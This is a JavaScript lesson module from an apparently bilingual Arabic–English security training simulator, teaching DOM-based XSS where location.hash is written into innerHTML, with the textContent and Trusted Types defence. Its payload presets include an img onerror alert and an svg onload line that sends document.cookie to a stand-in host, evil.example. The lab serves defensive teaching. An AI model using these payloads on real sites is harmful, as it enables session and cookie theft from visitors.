// المحطة 6 — XSS في الـ DOM (من غير ما يوصل للخادم أصلًا).
// الفكرة: سكربت الموقع بيقرأ location.hash ويحطه في innerHTML. الجزء اللي بعد #
// ما بيتبعتش للسيرفر، فأي فلتر أو WAF على السيرفر ما بيشوفهوش.
// الدفاع: textContent بدل innerHTML + Trusted Types.
SEC.define({
  num: 6, cat: 'web', icon: SEC.ICON.web,
  title: { ar: 'XSS في الـ DOM: الحمولة ما بتوصلش للسيرفر', en: 'DOM XSS: the payload never reaches the server' },
  subtitle: { ar: 'كل الحكاية جوه المتصفح', en: 'the whole thing happens in the browser' },
  card: {
    ar: 'الموقع بيقرأ اسمًا من العنوان ويحطه بـ innerHTML. اللي بعد # ما بيتبعتش للسيرفر، فسجلات السيرفر والفلتر ما بيشوفوش الحمولة خالص.',
    en: 'The site reads a name from the URL and writes it with innerHTML. Whatever follows # never reaches the server, so server logs and filters never see the payload.'
  },
  fact: {
    ar: 'الكود في الصفحة: document.getElementById(\'hi\').innerHTML = decodeURIComponent(location.hash.slice(1)). المتصفح بيحوّل النص لوسوم. نتيجتان: (1) مفيش أثر في سجل السيرفر — الطلب هو GET /welcome بس، (2) ترميز المخرجات على السيرفر مش هينفع، لأن النص ما عدّاش عليه.',
    en: 'The page runs document.getElementById(\'hi\').innerHTML = decodeURIComponent(location.hash.slice(1)). The browser turns that text into tags. Two consequences: the server log shows only GET /welcome, and server-side output encoding cannot help because the text never passed through the server.'
  },
  tryThis: {
    ar: 'شغّل الحمولة: لاحظ إن سجل السيرفر مفيهوش أي أثر للحمولة، والتنفيذ حصل في المتصفح. بعدها فعّل الدفاع: الحل هنا في الكود الأمامي نفسه — textContent وTrusted Types.',
    en: 'Run the payload and notice the server log holds no trace of it; execution happened in the browser. Then switch the defence on: the fix lives in the front-end code itself, with textContent and Trusted Types.'
  },
  takeaway: {
    ar: '<b>الخلاصة:</b> فيه XSS ما بيعدّيش على السيرفر، فالحل في المتصفح: <b>textContent</b> للنص، و<b>Trusted Types</b> بتمنع تمرير نص غير موثوق لـ innerHTML من الأساس.',
    en: '<b>Takeaway:</b> some XSS never touches the server, so the fix is in the browser: <b>textContent</b> for text, and <b>Trusted Types</b> to stop untrusted strings reaching innerHTML at all.'
  },
  source: { label: 'OWASP Cheat Sheet — DOM based XSS Prevention', url: 'https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html' },
  mitre: 'T1059.007',
  target: {
    name: { ar: 'متجر نور — صفحة الترحيب', en: 'Noor Shop — welcome page' },
    url: 'https://shop.example/welcome#',
    stack: { ar: 'جافاسكربت أمامي، innerHTML على location.hash', en: 'front-end JS, innerHTML on location.hash' },
    holds: { ar: 'جلسة الزائر داخل الصفحة', en: 'the visitor session inside the page' }
  },
  control: {
    name: { ar: 'textContent + Trusted Types', en: 'textContent + Trusted Types' },
    layer: { ar: 'الكود الأمامي', en: 'front-end code' },
    how: {
      ar: 'textContent بيحط النص كـ«نص» مش HTML، فالوسوم بتظهر كما هي. وTrusted Types بيخلّي innerHTML يرفض أي نص عادي ولو بتحويل صريح — يعني أي محاولة حقن بترجع خطأ في الـ console.',
      en: 'textContent writes the value as text, not markup, so tags appear literally. Trusted Types makes innerHTML reject plain strings without an explicit trusted conversion, so an injection attempt raises a console error.'
    }
  },
  payload: {
    label: { ar: 'الجزء اللي بعد # في العنوان', en: 'the part after # in the URL' },
    value: '<img src=x onerror=alert(document.domain)>',
    presets: [
      { label: 'img onerror', value: '<img src=x onerror=alert(document.domain)>' },
      { label: 'svg onload', value: '<svg onload=fetch("//evil.example/d?c="+document.cookie)>' },
      { label: { ar: 'اسم عادي', en: 'an ordinary name' }, value: 'محمد' }
    ]
  },
  metrics: [
    { key: 'server', label: { ar: 'أثر في سجل السيرفر', en: 'trace in server log' } },
    { key: 'exec', label: { ar: 'تنفيذ في المتصفح', en: 'executed in browser' } },
    { key: 'tt', label: { ar: 'حجب Trusted Types', en: 'Trusted Types blocks' } }
  ],
  run: function (p) {
    var pl = (p.payload || '').trim();
    var tag = /<|\bonerror\s*=|\bonload\s*=/i.test(pl);
    var lines = [], verdict, state = [], metrics;

    lines.push({ k: 'req', t: 'GET /welcome HTTP/1.1  Host: shop.example   (the part after # is never sent)' });

    if (!p.defended) {
      lines.push({ k: 'log', t: 'server  GET /welcome 200 — server log holds no trace of the payload' });
      lines.push({ k: 'log', t: 'browser  location.hash = "#' + pl.slice(0, 60) + '"' });
      if (tag) {
        lines.push({ k: 'log', t: 'browser  el.innerHTML = "<img src=x onerror=…>"  → img element created' });
        lines.push({ k: 'log', t: 'browser  img.onerror fired → alert(document.domain)' });
        lines.push({ k: 'state', t: 'alert: shop.example' });
        lines.push({ k: 'note', t: { ar: 'السيرفر ما شافش حمولة أصلًا: الطلب كان GET /welcome. أي فلتر على السيرفر أعمى هنا.', en: 'The server never saw a payload: the request was GET /welcome. Any server-side filter is blind here.' } });
        verdict = { ok: true, text: { ar: 'الكود اتنفّذ في المتصفح، وسجل السيرفر نظيف تمامًا — ودي المشكلة.', en: 'The code ran in the browser while the server log stayed clean, which is exactly the problem.' } };
        state = [
          { k: 'server_log', v: 'GET /welcome 200 (no query, no hash)' },
          { k: 'sink', v: "el.innerHTML = decodeURIComponent(location.hash.slice(1))" },
          { k: 'dom_after', v: '<div id="hi"><img src="x" onerror="alert(document.domain)"></div>' },
          { k: 'executed', v: 'alert(shop.example)' }
        ];
        metrics = { server: 'none', exec: '✔', tt: '0' };
      } else {
        lines.push({ k: 'log', t: 'browser  el.innerHTML = "' + pl.slice(0, 30) + '"  → plain text, no tags' });
        lines.push({ k: 'note', t: { ar: 'اسم عادي: مفيش وسوم، فمفيش تنفيذ.', en: 'An ordinary name: no tags, so no execution.' } });
        verdict = { ok: false, text: { ar: 'نص عادي: اتعرض كاسم في الصفحة.', en: 'Plain text: it displayed as a name.' } };
        state = [{ k: 'dom_after', v: '<div id="hi">' + pl + '</div>' }];
        metrics = { server: 'none', exec: '—', tt: '0' };
      }
    } else {
      lines.push({ k: 'log', t: 'server  GET /welcome 200 — the same clean log' });
      lines.push({ k: 'log', t: 'browser  el.textContent = decodeURIComponent(location.hash.slice(1))' });
      lines.push({ k: 'log', t: 'browser  require-trusted-types-for \'script\' — innerHTML rejects plain strings' });
      if (tag) {
        lines.push({ k: 'log', t: 'browser  TypeError: Failed to set the \'innerHTML\' property: TrustedHTML required' });
      }
      lines.push({ k: 'res', t: 'the page shows the literal text: ' + pl.slice(0, 48) });
      lines.push({ k: 'note', t: { ar: 'الدفاع هنا في الكود الأمامي: مفيش sink بيحوّل نص لوسوم، والسياسة بتمنع أي كود مستقبلي يرجّع العادة دي.', en: 'The defence lives in the front-end code: no sink turns text into tags, and the policy stops future code from bringing the habit back.' } });
      verdict = { ok: false, text: { ar: 'النص اتعرض حرفيًا، وأي محاولة لـ innerHTML بترجع خطأ من السياسة.', en: 'The text displayed literally, and any innerHTML attempt fails against the policy.' } };
      state = [
        { k: 'sink', v: 'el.textContent = … (no innerHTML)' },
        { k: 'policy', v: "require-trusted-types-for 'script'" },
        { k: 'dom_after', v: '<div id="hi">&lt;img src=x onerror=…&gt;  (text)' },
        { k: 'executed', v: 'none' }
      ];
      metrics = { server: 'none', exec: '—', tt: tag ? '1' : '0' };
    }
    return { lines: lines, verdict: verdict, state: state, metrics: metrics };
  }
});
